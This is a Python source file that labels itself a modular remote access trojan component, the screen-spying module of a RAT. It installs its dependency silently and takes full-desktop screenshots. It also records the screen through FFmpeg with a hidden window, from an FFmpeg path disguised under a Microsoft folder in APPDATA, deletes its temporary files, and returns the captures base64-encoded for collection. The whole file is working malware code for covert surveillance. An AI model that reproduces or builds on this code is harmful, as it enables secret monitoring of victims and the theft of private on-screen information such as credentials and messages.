# Screen Module - Screen Recording and Screenshots
# Modular RAT component

import subprocess
import sys
import os
import base64
import tempfile
import uuid
from datetime import datetime

def check_deps():
    try:
        import mss
    except ImportError:
        subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'mss', '-q'])

check_deps()
import mss
import mss.tools

APPDATA = os.environ.get('APPDATA', '')
FFMPEG_PATH = os.path.join(APPDATA, "Microsoft", "Windows", "FFmpeg", "ffmpeg.exe")

RECORD_PRESETS = {
    "high": {"resolution": "1920x1080", "fps": 30, "crf": 20},
    "medium": {"resolution": "1280x720", "fps": 20, "crf": 25},
    "low": {"resolution": "854x480", "fps": 15, "crf": 30}
}

def is_ffmpeg_installed():
    return os.path.exists(FFMPEG_PATH) or any(
        os.path.exists(os.path.join(p, 'ffmpeg.exe')) 
        for p in os.environ.get('PATH', '').split(';')
    )

def get_ffmpeg():
    return FFMPEG_PATH if os.path.exists(FFMPEG_PATH) else 'ffmpeg'

def screenshot():
    """Capture screenshot"""
    try:
        with mss.mss() as sct:
            monitor = sct.monitors[0]
            img = sct.grab(monitor)
            png_bytes = mss.tools.to_png(img.rgb, img.size)
            return {
                "data": base64.b64encode(png_bytes).decode(),
                "filename": f"screen_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png",
                "size": len(png_bytes)
            }
    except Exception as e:
        return {"error": str(e)}

def record_screen(duration=10, quality="medium"):
    """Record screen using FFmpeg"""
    if not is_ffmpeg_installed():
        return {"error": "FFmpeg not installed"}
    
    q = RECORD_PRESETS.get(quality, RECORD_PRESETS["medium"])
    duration = min(max(duration, 1), 120)
    output = os.path.join(tempfile.gettempdir(), f"scr_{uuid.uuid4().hex[:6]}.mp4")
    
    cmd = [
        get_ffmpeg(), '-y',
        '-f', 'gdigrab', '-framerate', str(q['fps']),
        '-video_size', q['resolution'], '-i', 'desktop',
        '-t', str(duration),
        '-c:v', 'libx264', '-preset', 'ultrafast', '-crf', str(q['crf']),
        '-pix_fmt', 'yuv420p', output
    ]
    
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
        proc.communicate(timeout=duration + 30)
        
        if os.path.exists(output) and os.path.getsize(output) > 1000:
            with open(output, 'rb') as f:
                data = base64.b64encode(f.read()).decode()
            size = os.path.getsize(output)
            os.remove(output)
            return {"data": data, "filename": "screen.mp4", "size": size}
        return {"error": "Recording failed"}
    except Exception as e:
        return {"error": str(e)}
    finally:
        try: os.remove(output)
        except: pass

# CLI entry point
if __name__ == "__main__":
    import json
    if len(sys.argv) > 1:
        action = sys.argv[1]
        if action == "--screenshot":
            print(json.dumps(screenshot()))
        elif action == "--record":
            dur = int(sys.argv[2]) if len(sys.argv) > 2 else 10
            qual = sys.argv[3] if len(sys.argv) > 3 else "medium"
            print(json.dumps(record_screen(dur, qual)))
